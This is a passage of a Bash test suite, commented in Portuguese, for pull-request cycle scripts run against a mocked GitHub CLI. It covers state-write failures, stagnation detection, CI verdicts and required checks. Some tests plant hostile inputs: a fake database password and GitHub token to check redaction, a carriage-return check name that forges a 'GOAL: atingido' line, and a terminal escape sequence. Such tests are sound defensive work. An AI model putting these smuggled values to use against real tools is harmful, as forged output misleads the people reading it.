  grep -Fq 'mudou' "$tmp/cycle-abs-3.out" || fail "cobertura interna com bot ausente deveria virar mudou: $(grep '^CICLO' "$tmp/cycle-abs-3.out")"
  "$here/cycle.sh" end 99 acme/demo >/dev/null
  unset GH_MOCK_CFG GH_MOCK_COMMENTS

  # Estado que não grava (disco cheio no tmpfs do XDG_RUNTIME_DIR): sem ele o
  # próximo begin recomeça em `início` com deadline novo — orçamento infinito.
  nowrite_bin="$tmp/nowrite-bin"; mkdir -p "$nowrite_bin"
  # `type -P`: com mktemp exportado como função, `command -v` devolveria o nome
  # e o exec do falso chamaria a si mesmo.
  real_mktemp=$(type -P mktemp); [ -x "$real_mktemp" ] || fail "mktemp real não encontrado"
  printf '#!/bin/sh\ncase "$*" in *.state.*) echo "mktemp: falha simulada" >&2; exit 1 ;; esac\nexec %s "$@"\n' "$real_mktemp" >"$nowrite_bin/mktemp"
  chmod +x "$nowrite_bin/mktemp"
  # O mv é o último passo da escrita atômica: falha nele também é estado não gravado.
  nomv_bin="$tmp/nomv-bin"; mkdir -p "$nomv_bin"
  real_mv=$(type -P mv); [ -x "$real_mv" ] || fail "mv real não encontrado"
  printf '#!/bin/sh\ncase "$*" in *.state.*) echo "mv: falha simulada" >&2; exit 1 ;; esac\nexec %s "$@"\n' "$real_mv" >"$nomv_bin/mv"
  chmod +x "$nomv_bin/mv"
  # cat que escreve metade e falha (disco enche no meio): o parcial não pode ficar.
  halfcat_bin="$tmp/halfcat-bin"; mkdir -p "$halfcat_bin"
  real_cat=$(type -P cat); [ -x "$real_cat" ] || fail "cat real não encontrado"
  printf '#!/bin/sh\ncase "$(readlink /proc/$$/fd/1 2>/dev/null)" in *.state.*) printf "{" ; exit 1 ;; esac\nexec %s "$@"\n' "$real_cat" >"$halfcat_bin/cat"
  chmod +x "$halfcat_bin/cat"
  set +e
  PATH="$nowrite_bin:$PATH" "$here/cycle.sh" begin 99 acme/demo 60 >"$tmp/cycle-nowrite-1.out" 2>&1; nw1_rc=$?
  "$here/cycle.sh" begin 99 acme/demo 60 >/dev/null 2>&1
  PATH="$nowrite_bin:$PATH" "$here/cycle.sh" pushed 99 acme/demo >"$tmp/cycle-nowrite-push.out" 2>&1; nwp_rc=$?
  PATH="$nowrite_bin:$PATH" "$here/cycle.sh" begin 99 acme/demo 60 >"$tmp/cycle-nowrite-2.out" 2>&1; nw2_rc=$?
  set -e
  for n in 1 2; do
    rc_var="nw${n}_rc"
    grep -q '^CICLO: .*PROGRESSO: indeterminado (estado do ciclo não gravado' "$tmp/cycle-nowrite-$n.out" && [ "${!rc_var}" -eq 4 ] \
      || fail "begin $n com estado sem gravar deveria ser indeterminado/exit 4, saiu ${!rc_var}: $(grep '^CICLO' "$tmp/cycle-nowrite-$n.out")"
  done
  [ "$nwp_rc" -ne 0 ] && ! grep -q 'push marcado' "$tmp/cycle-nowrite-push.out" \
    || fail "pushed com estado sem gravar disse que marcou (rc $nwp_rc): $(cat "$tmp/cycle-nowrite-push.out")"
  "$here/cycle.sh" end 99 acme/demo >/dev/null
  # O halfcat decide pelo destino do stdout em /proc: fora do Linux, só o nomv roda.
  bs=nomv; if [ -d "/proc/$$/fd" ]; then bs="nomv halfcat"; else echo "pulado: cycle.sh halfcat (sem /proc/<pid>/fd)"; fi
  for b in $bs; do
    set +e
    PATH="$tmp/$b-bin:$PATH" "$here/cycle.sh" begin 99 acme/demo 60 >"$tmp/cycle-$b.out" 2>&1; b_rc=$?
    set -e
    grep -q '^CICLO: .*PROGRESSO: indeterminado (estado do ciclo não gravado' "$tmp/cycle-$b.out" && [ "$b_rc" -eq 4 ] \
      || fail "begin com $b deveria ser indeterminado/exit 4, saiu $b_rc: $(grep '^CICLO' "$tmp/cycle-$b.out")"
    left_tmp=$(find "$runtime/groundfast" -name '.state.*' | head -1)
    [ -z "$left_tmp" ] || fail "begin com $b deixou temporário órfão: $left_tmp"
    "$here/cycle.sh" end 99 acme/demo >/dev/null
  done
  # Objetivo atingido não vira indeterminado: não há próximo ciclo a orçar.
  set +e
  GROUNDFAST_CODERABBIT=off GH_MOCK_STRICT=1 PATH="$nowrite_bin:$PATH" \
    "$here/cycle.sh" begin 99 acme/demo 60 >"$tmp/cycle-nowrite-ok.out" 2>&1; nwok_rc=$?
  set -e
  [ "$nwok_rc" -eq 0 ] && ! grep -q 'indeterminado' "$tmp/cycle-nowrite-ok.out" \
    || fail "objetivo atingido com estado sem gravar deveria seguir exit 0, saiu $nwok_rc: $(grep '^CICLO' "$tmp/cycle-nowrite-ok.out")"
  "$here/cycle.sh" end 99 acme/demo >/dev/null
)

# Commit local à frente do head remoto (base integrada, fix commitado) ainda
# não foi pushado: fingerprint igual não é estagnação (#95) — mas o mesmo HEAD
# local parado de um ciclo para o outro (push falhando) ainda estagna.
cycle_local="$tmp/cycle-local"
mkdir -p "$cycle_local"
git -C "$cycle_local" init -q -b main
git -C "$cycle_local" remote add origin https://github.com/acme/demo.git
cl_commit() { git -C "$cycle_local" -c user.name=t -c user.email=t@t commit -q --allow-empty -m "$1"; }
cl_commit A
local_a=$(git -C "$cycle_local" rev-parse HEAD)
cycle_at_local() {  # cycle.sh no cycle_local; head remoto do PR = $remote_head (default: commit A)
  (cd "$cycle_local" && env PATH="$cycle_bin:$base_path" XDG_RUNTIME_DIR="$runtime" GH_MOCK_HEAD="${remote_head:-$local_a}" "$here/cycle.sh" "$@")
}
cl_expect() {  # <arquivo> <trecho> — o trecho tem de estar na saída do begin
  grep -Fq "$2" "$1" || fail "esperava '$2': $(grep '^CICLO' "$1")"
}

cycle_at_local begin 99 acme/demo 60 >/dev/null || true
cycle_at_local begin 99 acme/demo 60 >"$tmp/cycle-same.out" || true
cl_expect "$tmp/cycle-same.out" 'ESTAGNADO (ciclo anterior sem push'
cycle_at_local end 99 acme/demo >/dev/null

cycle_at_local begin 99 acme/demo 60 >/dev/null || true
cl_commit B
cycle_at_local begin 99 acme/demo 60 >"$tmp/cycle-ahead.out" || true
cl_expect "$tmp/cycle-ahead.out" 'aguardando (commit local ainda sem push)'
cycle_at_local begin 99 acme/demo 60 >"$tmp/cycle-ahead-stuck.out" || true
cl_expect "$tmp/cycle-ahead-stuck.out" 'ESTAGNADO (commit local continua sem push'
cycle_at_local end 99 acme/demo >/dev/null

# Commit local vence o contador de rate limit: sem ele, o 4º ciclo estagnaria
# pelo bot com o commit ainda no disco.
rl_head=$(git -C "$cycle_local" rev-parse HEAD)
for _ in 1 2 3; do
  GH_MOCK_CR=rate_limited GH_MOCK_RD=CHANGES_REQUESTED remote_head=$rl_head cycle_at_local begin 99 acme/demo 60 >"$tmp/cycle-rl-local.out" || true
done
cl_expect "$tmp/cycle-rl-local.out" 'aguardando (bot em rate limit, ciclo 2 de 3'
cl_commit C
GH_MOCK_CR=rate_limited GH_MOCK_RD=CHANGES_REQUESTED remote_head=$rl_head cycle_at_local begin 99 acme/demo 60 >"$tmp/cycle-rl-local.out" || true
cl_expect "$tmp/cycle-rl-local.out" 'aguardando (commit local ainda sem push)'
cycle_at_local end 99 acme/demo >/dev/null

# Head do PR fora da história local (git sai 1) estagna; objeto ausente (git
# sai 128) estagna e avisa no stderr.
git -C "$cycle_local" switch -q --orphan outra
cl_commit X
other_head=$(git -C "$cycle_local" rev-parse HEAD)
git -C "$cycle_local" switch -q main
remote_head=$other_head cycle_at_local begin 99 acme/demo 60 >/dev/null || true
cl_commit D
remote_head=$other_head cycle_at_local begin 99 acme/demo 60 >"$tmp/cycle-diverged.out" || true
cl_expect "$tmp/cycle-diverged.out" 'ESTAGNADO (ciclo anterior sem push'
cycle_at_local end 99 acme/demo >/dev/null
missing=0123456789abcdef0123456789abcdef01234567
remote_head=$missing cycle_at_local begin 99 acme/demo 60 >/dev/null 2>&1 || true
cl_commit E
remote_head=$missing cycle_at_local begin 99 acme/demo 60 >"$tmp/cycle-missing.out" 2>&1 || true
cl_expect "$tmp/cycle-missing.out" 'ESTAGNADO (ciclo anterior sem push'
cl_expect "$tmp/cycle-missing.out" 'aviso: HEAD local não verificado'
cycle_at_local end 99 acme/demo >/dev/null
echo "ok cycle"

# Roda o pr-goal.sh na fixture cycle_bin com env extra; exit em <nome>.rc.
run_goal() {  # <nome> <env...>
  local name="$1"; shift
  set +e
  env PATH="$cycle_bin:$PATH" "$@" "$here/pr-goal.sh" 99 acme/demo >"$tmp/goal-$name.out" 2>&1
  echo "$?" >"$tmp/goal-$name.rc"
  set -e
}

# pr-state.sh: texto de terceiro (corpo da thread, descrição do status do bot)
# é mascarado ANTES de qualquer corte. A senha começa na coluna ~150 do corpo e
# o token na 111 da descrição: os cortes antigos (160 e 120, no jq) os partiam,
# e o pedaço deixava de casar o padrão.
filler=$(printf 'x%.0s' {1..130})
threads=$(jq -cn --arg b "${filler}postgres://admin:SenhaSecreta123@db/app" \
  '[{id:"T1",isResolved:false,isOutdated:false,path:"a.ts",line:3,comments:{nodes:[{databaseId:5,author:{login:"bot"},body:$b}]}}]')
env GROUNDFAST_CODERABBIT=on PATH="$cycle_bin:$PATH" GH_MOCK_THREADS="$threads" GH_MOCK_CR=rate_limited \
  GH_MOCK_CR_DESC="Review rate limited — $(printf 'x%.0s' {1..88}) ghp_$(printf 'a%.0s' {1..36})" \
  "$here/pr-state.sh" 99 acme/demo >"$tmp/pr-state.out" 2>&1 || fail "pr-state.sh saiu $?"
grep -q 'SenhaSecreta' "$tmp/pr-state.out" && fail "pr-state.sh vazou pedaço de senha: $(grep -o 'postgres[^ ]*' "$tmp/pr-state.out")"
grep -Fq 'postgres://admin:[REDACTED]@db' "$tmp/pr-state.out" || fail "pr-state.sh não mascarou a URL da thread: $(grep -o 'postgres[^ ]*' "$tmp/pr-state.out")"
# Duas causas, dois motivos: token inteiro = linha sem redact; pedaço = corte antes da máscara.
grep -Eq 'ghp_a{36}' "$tmp/pr-state.out" && fail "pr-state.sh imprimiu CR_BOT sem redação: $(grep -m1 '^coderabbit:' "$tmp/pr-state.out")"
grep -Eq 'ghp_a{1,35}([^a]|$)' "$tmp/pr-state.out" && fail "descrição do bot cortada antes da máscara (cr-status.sh): $(grep -o 'ghp_a*' "$tmp/pr-state.out")"
grep -q '^coderabbit: .*ghp_\[REDACTED\]' "$tmp/pr-state.out" || fail "pr-state.sh: linha coderabbit sem a descrição redigida: $(grep -m1 '^coderabbit:' "$tmp/pr-state.out")"

# CheckRun em andamento pelo `gh pr view --json`: conclusion vem "" (zero value
# do Go), não null. CI rodando é pendente — vermelho mandaria ler log e o
# fingerprint ci=red faria o cycle.sh estagnar com a CI ainda em curso.
run_goal ci-running GH_MOCK_ROLLUP='[{"__typename":"CheckRun","name":"test","conclusion":"","status":"IN_PROGRESS","completedAt":"0001-01-01T00:00:00Z"},{"__typename":"CheckRun","name":"lint","conclusion":"SUCCESS","status":"COMPLETED"}]'
grep -q '^FAIL  1 CI ainda em curso' "$tmp/goal-ci-running.out" || fail "CI em andamento não saiu pendente: $(grep -m1 ' 1 CI' "$tmp/goal-ci-running.out")"
grep -q '|ci=pending|' "$tmp/goal-ci-running.out" || fail "fingerprint de CI em andamento deveria ter ci=pending"
echo "ok pr-goal ci em andamento"
# Os outros ramos do critério 1: verde (StatusContext, NEUTRAL e SKIPPED
# inclusive), vermelho, e check sem nenhum campo preenchido (pendente).
run_goal ci-green GH_MOCK_ROLLUP='[{"__typename":"CheckRun","name":"a","conclusion":"SUCCESS","status":"COMPLETED"},{"__typename":"StatusContext","context":"ci/x","state":"SUCCESS"},{"__typename":"CheckRun","name":"b","conclusion":"NEUTRAL","status":"COMPLETED"},{"__typename":"CheckRun","name":"c","conclusion":"SKIPPED","status":"COMPLETED"}]'
grep -q '^PASS  1 CI verde' "$tmp/goal-ci-green.out" || fail "CI verde não passou o critério 1: $(grep -m1 ' 1 CI' "$tmp/goal-ci-green.out")"
grep -q '|ci=green|' "$tmp/goal-ci-green.out" || fail "fingerprint de CI verde deveria ter ci=green"
run_goal ci-red GH_MOCK_ROLLUP='[{"__typename":"CheckRun","name":"a","conclusion":"FAILURE","status":"COMPLETED"},{"__typename":"CheckRun","name":"b","conclusion":"SUCCESS","status":"COMPLETED"}]'
grep -q '^FAIL  1 CI check vermelho' "$tmp/goal-ci-red.out" || fail "CI vermelha não saiu vermelha: $(grep -m1 ' 1 CI' "$tmp/goal-ci-red.out")"
grep -q '|ci=red|' "$tmp/goal-ci-red.out" || fail "fingerprint de CI vermelha deveria ter ci=red"
run_goal ci-blank GH_MOCK_ROLLUP='[{"__typename":"CheckRun","name":"a","conclusion":"","status":""}]'
grep -q '|ci=pending|' "$tmp/goal-ci-blank.out" || fail "check sem campo preenchido deveria ser ci=pending"
echo "ok pr-goal ci verde/vermelho/vazio"

# Check obrigatório ausente no head (issue #112): a delivery do push se perdeu,
# o `gate` nunca foi criado e o rollup só tem o CodeRabbit. Nem pr-goal nem
# wait-ci podem dizer verde.
cr_only='[{"__typename":"StatusContext","context":"CodeRabbit","state":"SUCCESS"}]'
gate_ok='[{"__typename":"CheckRun","name":"gate","conclusion":"SUCCESS","status":"COMPLETED"},{"__typename":"StatusContext","context":"CodeRabbit","state":"SUCCESS"}]'
run_goal req-missing GH_MOCK_REQ='["gate"]' GH_MOCK_ROLLUP="$cr_only"
grep -q '^FAIL  1 CI check obrigatório gate ausente no head' "$tmp/goal-req-missing.out" || fail "gate obrigatório ausente não reprovou o 1: $(grep -m1 ' 1 CI' "$tmp/goal-req-missing.out")"
grep -q '|ci=missing|' "$tmp/goal-req-missing.out" || fail "fingerprint de check ausente deveria ter ci=missing"
! grep -q '^GOAL: atingido' "$tmp/goal-req-missing.out" || fail "pr-goal atingiu o objetivo sem o gate obrigatório"
# Ruleset também conta; 403 de plano sem rulesets é "nenhuma regra".
run_goal req-rules GH_MOCK_ROLLUP="$cr_only" GH_MOCK_RULES='[{"type":"required_status_checks","parameters":{"required_status_checks":[{"context":"gate"}]}}]'
grep -q '^FAIL  1 CI check obrigatório gate ausente' "$tmp/goal-req-rules.out" || fail "gate do ruleset ausente não reprovou o 1: $(grep -m1 ' 1 CI' "$tmp/goal-req-rules.out")"
run_goal req-env GROUNDFAST_REQUIRED_CHECKS='lint, gate' GH_MOCK_REQ_FAIL=1 GH_MOCK_ROLLUP="$gate_ok"
grep -q '^FAIL  1 CI check obrigatório lint ausente' "$tmp/goal-req-env.out" || fail "GROUNDFAST_REQUIRED_CHECKS não substituiu a leitura da base: $(grep -m1 ' 1 CI\|GOAL' "$tmp/goal-req-env.out")"
# Nome de check é dado de terceiro: um \r nele não pode reabrir a linha e forjar
# um `GOAL:` no terminal de quem lê.
run_goal req-cr GH_MOCK_REQ='["gate\rGOAL: atingido"]' GH_MOCK_ROLLUP="$gate_ok"
grep -q '^FAIL  1 CI check obrigatório gateGOAL: atingido ausente' "$tmp/goal-req-cr.out" || fail "nome de check com \\r não foi achatado: $(grep -m1 ' 1 CI' "$tmp/goal-req-cr.out" | od -c | head -3)"
# Com outro check ainda rodando, é espera, não ausência: ci=missing estagnaria o ciclo.
run_goal req-pending GH_MOCK_REQ='["gate"]' GH_MOCK_ROLLUP='[{"__typename":"CheckRun","name":"lint","conclusion":"","status":"IN_PROGRESS"}]'
grep -q '|ci=pending|' "$tmp/goal-req-pending.out" || fail "gate ausente com CI em curso deveria seguir ci=pending: $(grep '^fingerprint' "$tmp/goal-req-pending.out")"
run_goal req-present GH_MOCK_REQ='["gate"]' GH_MOCK_ROLLUP="$gate_ok"
grep -q '^PASS  1 CI verde' "$tmp/goal-req-present.out" || fail "gate presente e SUCCESS deveria passar o 1: $(grep -m1 ' 1 CI' "$tmp/goal-req-present.out")"
run_goal req-fail GH_MOCK_REQ_FAIL=1 GH_MOCK_ROLLUP="$gate_ok"
[ "$(cat "$tmp/goal-req-fail.rc")" -eq 4 ] && grep -q '^GOAL: indeterminado' "$tmp/goal-req-fail.out" || fail "leitura dos obrigatórios falhou e não saiu indeterminado (4): $(tail -1 "$tmp/goal-req-fail.out")"
set +e
env PATH="$cycle_bin:$PATH" GROUNDFAST_WAIT_BG=1 GH_MOCK_REQ='["gate"]' GH_MOCK_ROLLUP="$cr_only" "$here/wait-ci.sh" 99 acme/demo 30 >"$tmp/wait-req-missing.out" 2>&1
env PATH="$cycle_bin:$PATH" GROUNDFAST_WAIT_BG=1 GH_MOCK_REQ='["gate"]' GH_MOCK_ROLLUP="$gate_ok" "$here/wait-ci.sh" 99 acme/demo 30 >"$tmp/wait-req-ok.out" 2>&1
set -e
[ "$(tail -1 "$tmp/wait-req-missing.out")" = "VEREDITO: pendente — check obrigatório gate ausente no head" ] || fail "wait-ci sem o gate obrigatório: $(tail -1 "$tmp/wait-req-missing.out")"
[ "$(tail -1 "$tmp/wait-req-ok.out")" = "VEREDITO: verde — todos os checks passaram" ] || fail "wait-ci com gate SUCCESS mudou: $(tail -1 "$tmp/wait-req-ok.out")"
# Rollup vazio: a única delivery se perdeu (o cenário exato do #112).
run_goal req-empty GH_MOCK_REQ='["gate"]' GH_MOCK_ROLLUP='[]'
grep -q '^FAIL  1 CI check obrigatório gate ausente' "$tmp/goal-req-empty.out" && grep -q '|ci=missing|' "$tmp/goal-req-empty.out" || fail "rollup vazio com gate obrigatório passou: $(grep -m1 ' 1 CI' "$tmp/goal-req-empty.out")"
# Protection e ruleset somam: o ruleset respondendo não apaga a protection.
run_goal req-union GH_MOCK_REQ='["gate"]' GH_MOCK_RULES='[{"type":"required_status_checks","parameters":{"required_status_checks":[{"context":"lint"}]}}]' GH_MOCK_ROLLUP='[{"__typename":"CheckRun","name":"lint","conclusion":"SUCCESS","status":"COMPLETED"}]'
grep -q '^FAIL  1 CI check obrigatório gate ausente' "$tmp/goal-req-union.out" || fail "ruleset apagou o gate da protection: $(grep -m1 ' 1 CI' "$tmp/goal-req-union.out")"
# Rulesets com erro que não é de plano: indeterminado, não "nenhuma regra".
run_goal req-rules-502 GH_MOCK_RULES=502 GH_MOCK_ROLLUP="$gate_ok"
[ "$(cat "$tmp/goal-req-rules-502.rc")" -eq 4 ] || fail "502 dos rulesets virou nenhuma regra: $(tail -1 "$tmp/goal-req-rules-502.out")"
# Env vazia é "nenhum obrigatório" sem ler a base; StatusContext casa pelo context.
run_goal req-env-empty GROUNDFAST_REQUIRED_CHECKS= GH_MOCK_REQ_FAIL=1 GH_MOCK_ROLLUP="$gate_ok"
grep -q '^PASS  1 CI verde' "$tmp/goal-req-env-empty.out" || fail "GROUNDFAST_REQUIRED_CHECKS vazia deveria dispensar a base: $(tail -1 "$tmp/goal-req-env-empty.out")"
run_goal req-context GH_MOCK_REQ='["CodeRabbit"]' GH_MOCK_ROLLUP="$cr_only"
grep -q '^PASS  1 CI' "$tmp/goal-req-context.out" || fail "obrigatório como StatusContext não casou: $(grep -m1 ' 1 CI' "$tmp/goal-req-context.out")"
# `sleep` falso: o wait-ci confirma "no checks reported" 3 vezes com 20 s de intervalo.
nosleep_bin="$tmp/nosleep-bin"; mkdir -p "$nosleep_bin"
printf '#!/bin/sh\nexit 0\n' >"$nosleep_bin/sleep"; chmod +x "$nosleep_bin/sleep"
# Resposta sem objeto protection, regras em JSON ilegível: leitura falhou, não "nenhum".
run_goal req-noprot GH_MOCK_REQ=noprot GH_MOCK_ROLLUP="$gate_ok"
[ "$(cat "$tmp/goal-req-noprot.rc")" -eq 4 ] || fail "branch sem objeto protection virou nenhum obrigatório: $(tail -1 "$tmp/goal-req-noprot.out")"
run_goal req-rules-bad GH_MOCK_RULES='{' GH_MOCK_ROLLUP="$gate_ok"
[ "$(cat "$tmp/goal-req-rules-bad.rc")" -eq 4 ] || fail "rulesets ilegíveis viraram nenhuma regra: $(tail -1 "$tmp/goal-req-rules-bad.out")"
# Regra obrigatória só na 2ª página do --slurp.
run_goal req-pages GH_MOCK_RULES_PAGES='[[{"type":"deletion"}],[{"type":"required_status_checks","parameters":{"required_status_checks":[{"context":"gate"}]}}]]' GH_MOCK_ROLLUP="$cr_only"
grep -q '^FAIL  1 CI check obrigatório gate ausente' "$tmp/goal-req-pages.out" || fail "regra da 2ª página de rulesets se perdeu: $(grep -m1 ' 1 CI' "$tmp/goal-req-pages.out")"
set +e
env PATH="$cycle_bin:$PATH" GROUNDFAST_WAIT_BG=1 GROUNDFAST_REQUIRED_CHECKS=gate GH_MOCK_VIEW_FAIL=1 "$here/wait-ci.sh" 99 acme/demo 30 >"$tmp/wait-req-viewfail.out" 2>&1
env PATH="$cycle_bin:$PATH" GROUNDFAST_WAIT_BG=1 GH_MOCK_REQ_FAIL=1 GH_MOCK_ROLLUP="$gate_ok" "$here/wait-ci.sh" 99 acme/demo 30 >"$tmp/wait-req-fail.out" 2>&1
env PATH="$nosleep_bin:$cycle_bin:$PATH" GROUNDFAST_WAIT_BG=1 GH_MOCK_NOCHECKS=1 GH_MOCK_REQ='["gate"]' GH_MOCK_ROLLUP='[]' "$here/wait-ci.sh" 99 acme/demo 30 >"$tmp/wait-req-nochecks.out" 2>&1
set -e
[ "$(tail -1 "$tmp/wait-req-fail.out")" = "VEREDITO: vermelho ou erro de leitura — não consegui ler os checks obrigatórios da base" ] || fail "wait-ci sem ler a base: $(tail -1 "$tmp/wait-req-fail.out")"
[ "$(tail -1 "$tmp/wait-req-nochecks.out")" = "VEREDITO: pendente — check obrigatório gate ausente no head" ] || fail "wait-ci 'sem CI' com gate obrigatório: $(tail -1 "$tmp/wait-req-nochecks.out")"
[ "$(tail -1 "$tmp/wait-req-viewfail.out")" = "VEREDITO: vermelho ou erro de leitura — não consegui comparar o rollup com os checks obrigatórios" ] || fail "wait-ci com env e gh pr view falhando: $(tail -1 "$tmp/wait-req-viewfail.out")"
echo "ok check obrigatório ausente no head"

# Issue #217: exit 0 do `gh pr checks` não é verde. O check obrigatório está
# no rollup de propósito — sem isso o gate do #112 já trocaria o verde por
# "ausente", e o teste não derrubaria a linha que classifica o bucket.
wait_ci_line() {
  local name=$1; shift
  env PATH="$nosleep_bin:$cycle_bin:$base_path" GROUNDFAST_WAIT_BG=1 "$@" \
    "$here/wait-ci.sh" 99 acme/demo 30 >"$tmp/wait-$name.out" 2>&1 || true
  tail -1 "$tmp/wait-$name.out"
}
fail_line=$'test\tfail\t15m16s\thttps://example.test/run/39648480590\t'
pass_line=$'test\tpass\t1m0s\thttps://example.test/ci\t'
pending_line=$'test\tpending\t0\thttps://example.test/run/1\t'
cancelled_roll='[{"__typename":"CheckRun","name":"test","conclusion":"CANCELLED","status":"COMPLETED"}]'
present_roll='[{"__typename":"CheckRun","name":"test","conclusion":"SUCCESS","status":"COMPLETED"}]'
running_roll='[{"__typename":"CheckRun","name":"test","conclusion":"","status":"IN_PROGRESS"}]'
esc=$'\x1b[?1049l'
[ "$(wait_ci_line 217-json-cancel \
  GH_MOCK_CHECKS_TEXT="$pass_line" \
  GH_MOCK_CHECKS_JSON='[{"name":"test","bucket":"cancel"}]' \
  GH_MOCK_REQ='["test"]' GH_MOCK_ROLLUP="$cancelled_roll")" \
  = "VEREDITO: vermelho ou erro de leitura — check em fail ou cancel" ] \
  || fail "bucket cancel com exit 0 virou sucesso: $(tail -1 "$tmp/wait-217-json-cancel.out")"
[ "$(wait_ci_line 217-text-fail \
  GH_MOCK_CHECKS_TEXT="$fail_line" GH_MOCK_CHECKS_JSON="$fail_line" \
  GH_MOCK_REQ='["test"]' GH_MOCK_ROLLUP="$cancelled_roll")" \
  = "VEREDITO: vermelho ou erro de leitura — check em fail ou cancel" ] \
  || fail "frame fail com exit 0 virou sucesso: $(tail -1 "$tmp/wait-217-text-fail.out")"
[ "$(wait_ci_line 217-json-fail \
  GH_MOCK_CHECKS_JSON='[{"name":"lint","bucket":"pass"},{"name":"test","bucket":"fail"}]' \
  GH_MOCK_REQ='["test"]' GH_MOCK_ROLLUP="$present_roll")" \
  = "VEREDITO: vermelho ou erro de leitura — check em fail ou cancel" ] \
  || fail "bucket fail com exit 0 virou sucesso: $(tail -1 "$tmp/wait-217-json-fail.out")"
[ "$(wait_ci_line 217-pending \
  GH_MOCK_CHECKS_TEXT="$pending_line" \
  GH_MOCK_CHECKS_JSON='[{"name":"test","bucket":"pending"}]' \
  GH_MOCK_REQ='["test"]' GH_MOCK_ROLLUP="$running_roll")" \
  = "VEREDITO: pendente — o watch terminou com check ainda em curso" ] \
  || fail "pending com exit 0 virou sucesso: $(tail -1 "$tmp/wait-217-pending.out")"
[ "$(wait_ci_line 217-pending-fail \
  GH_MOCK_CHECKS_JSON='[{"name":"test","bucket":"pending"},{"name":"lint","bucket":"cancel"}]')" \
  = "VEREDITO: pendente — o watch terminou com check ainda em curso" ] \
  || fail "pending+cancel não ficou pendente: $(tail -1 "$tmp/wait-217-pending-fail.out")"
[ "$(wait_ci_line 217-nochecks-exit0 \
  GH_MOCK_CHECKS_TEXT="no checks reported on the 'x' branch" \
  GH_MOCK_CHECKS_JSON="no checks reported on the 'x' branch" \
  GROUNDFAST_REQUIRED_CHECKS=)" \
  = "VEREDITO: sem CI — este PR não tem check configurado" ] \
  || fail "exit 0 sem checks virou verde: $(tail -1 "$tmp/wait-217-nochecks-exit0.out")"
[ "$(wait_ci_line 217-nochecks-req \
  GH_MOCK_CHECKS_TEXT="no checks reported on the 'x' branch" \
  GH_MOCK_CHECKS_JSON="no checks reported on the 'x' branch" \
  GH_MOCK_REQ='["gate"]' GH_MOCK_ROLLUP='[]')" \
  = "VEREDITO: pendente — check obrigatório gate ausente no head" ] \
  || fail "exit 0 sem checks e com gate obrigatório: $(tail -1 "$tmp/wait-217-nochecks-req.out")"
[ "$(wait_ci_line 217-empty \
  GH_MOCK_CHECKS_JSON='[]' \
  GH_MOCK_REQ='["gate"]' GH_MOCK_ROLLUP='[]')" \
  = "VEREDITO: pendente — check obrigatório gate ausente no head" ] \
  || fail "lista vazia com gate obrigatório virou sucesso: $(tail -1 "$tmp/wait-217-empty.out")"
[ "$(wait_ci_line 217-empty-noreq \
  GH_MOCK_CHECKS_JSON='[]' GROUNDFAST_REQUIRED_CHECKS=)" \
  = "VEREDITO: sem CI — este PR não tem check configurado" ] \
  || fail "lista vazia sem obrigatório virou verde: $(tail -1 "$tmp/wait-217-empty-noreq.out")"
[ "$(wait_ci_line 217-read-fail \
  GH_MOCK_CHECKS_TEXT="" GH_MOCK_CHECKS_JSON_RC=1 \
  GH_MOCK_CHECKS_JSON_ERR="HTTP 502: bad gateway")" \
  = "VEREDITO: vermelho ou erro de leitura — não consegui ler o estado dos checks" ] \
  || fail "leitura morta dos buckets virou sucesso: $(tail -1 "$tmp/wait-217-read-fail.out")"
[ "$(wait_ci_line 217-unknown \
  GH_MOCK_CHECKS_JSON='[{"name":"test"}]')" \
  = "VEREDITO: vermelho ou erro de leitura — não consegui classificar o bucket dos checks" ] \
  || fail "bucket ausente virou sucesso: $(tail -1 "$tmp/wait-217-unknown.out")"
[ "$(wait_ci_line 217-bogus \
  GH_MOCK_CHECKS_JSON='[{"name":"test","bucket":"bogus"}]')" \
  = "VEREDITO: vermelho ou erro de leitura — não consegui classificar o bucket dos checks" ] \
  || fail "bucket desconhecido virou sucesso: $(tail -1 "$tmp/wait-217-bogus.out")"
[ "$(wait_ci_line 217-stale-pass \
  GH_MOCK_CHECKS_TEXT="$(printf '%s\n%s%s' "$fail_line" "$esc" "$pass_line")" \
  GH_MOCK_CHECKS_JSON_RC=1 GH_MOCK_CHECKS_JSON_ERR="HTTP 502: bad gateway" \
  GH_MOCK_REQ='["test"]' GH_MOCK_ROLLUP="$present_roll")" \
  = "VEREDITO: verde — todos os checks passaram" ] \
  || fail "frame antigo em fail venceu o frame final: $(tail -1 "$tmp/wait-217-stale-pass.out")"
[ "$(wait_ci_line 217-final-fail \
  GH_MOCK_CHECKS_TEXT="$(printf '%s\n%s%s' "$pass_line" "$esc" "$fail_line")" \
  GH_MOCK_CHECKS_JSON_RC=1 GH_MOCK_CHECKS_JSON_ERR="HTTP 502: bad gateway" \
  GH_MOCK_REQ='["test"]' GH_MOCK_ROLLUP="$present_roll")" \
  = "VEREDITO: vermelho ou erro de leitura — check em fail ou cancel" ] \
  || fail "frame final em fail não reprovou: $(tail -1 "$tmp/wait-217-final-fail.out")"
[ "$(wait_ci_line 217-skip \
  GH_MOCK_CHECKS_JSON='[{"name":"test","bucket":"pass"},{"name":"lint","bucket":"skipping"}]' \
  GH_MOCK_REQ='["test","lint"]' \
  GH_MOCK_ROLLUP='[{"__typename":"CheckRun","name":"test","conclusion":"SUCCESS","status":"COMPLETED"},{"__typename":"CheckRun","name":"lint","conclusion":"SKIPPED","status":"COMPLETED"}]')" \
  = "VEREDITO: verde — todos os checks passaram" ] \
  || fail "pass+skipping deixou de ser verde: $(tail -1 "$tmp/wait-217-skip.out")"
[ "$(wait_ci_line 217-exit1 \
  GH_MOCK_CHECKS_RC=1 GH_MOCK_CHECKS_TEXT="$fail_line" \
  GH_MOCK_CHECKS_JSON='[{"name":"test","bucket":"pass"}]')" \
  = "VEREDITO: vermelho ou erro de leitura — exit 1" ] \
  || fail "exit 1 foi reclassificado pelo JSON: $(tail -1 "$tmp/wait-217-exit1.out")"
[ "$(wait_ci_line 217-exit8 \
  GH_MOCK_CHECKS_RC=8 GH_MOCK_CHECKS_TEXT="$(printf '%s\n%s' "$fail_line" "$pending_line")")" \
  = "VEREDITO: pendente — o watch terminou com check ainda em curso" ] \
  || fail "exit 8 deixou de ser pendente: $(tail -1 "$tmp/wait-217-exit8.out")"
[ "$(wait_ci_line 217-sem-ci GH_MOCK_NOCHECKS=1 GROUNDFAST_REQUIRED_CHECKS=)" \
  = "VEREDITO: sem CI — este PR não tem check configurado" ] \
  || fail "sem checks e sem obrigatório deixou de ser sem CI: $(tail -1 "$tmp/wait-217-sem-ci.out")"
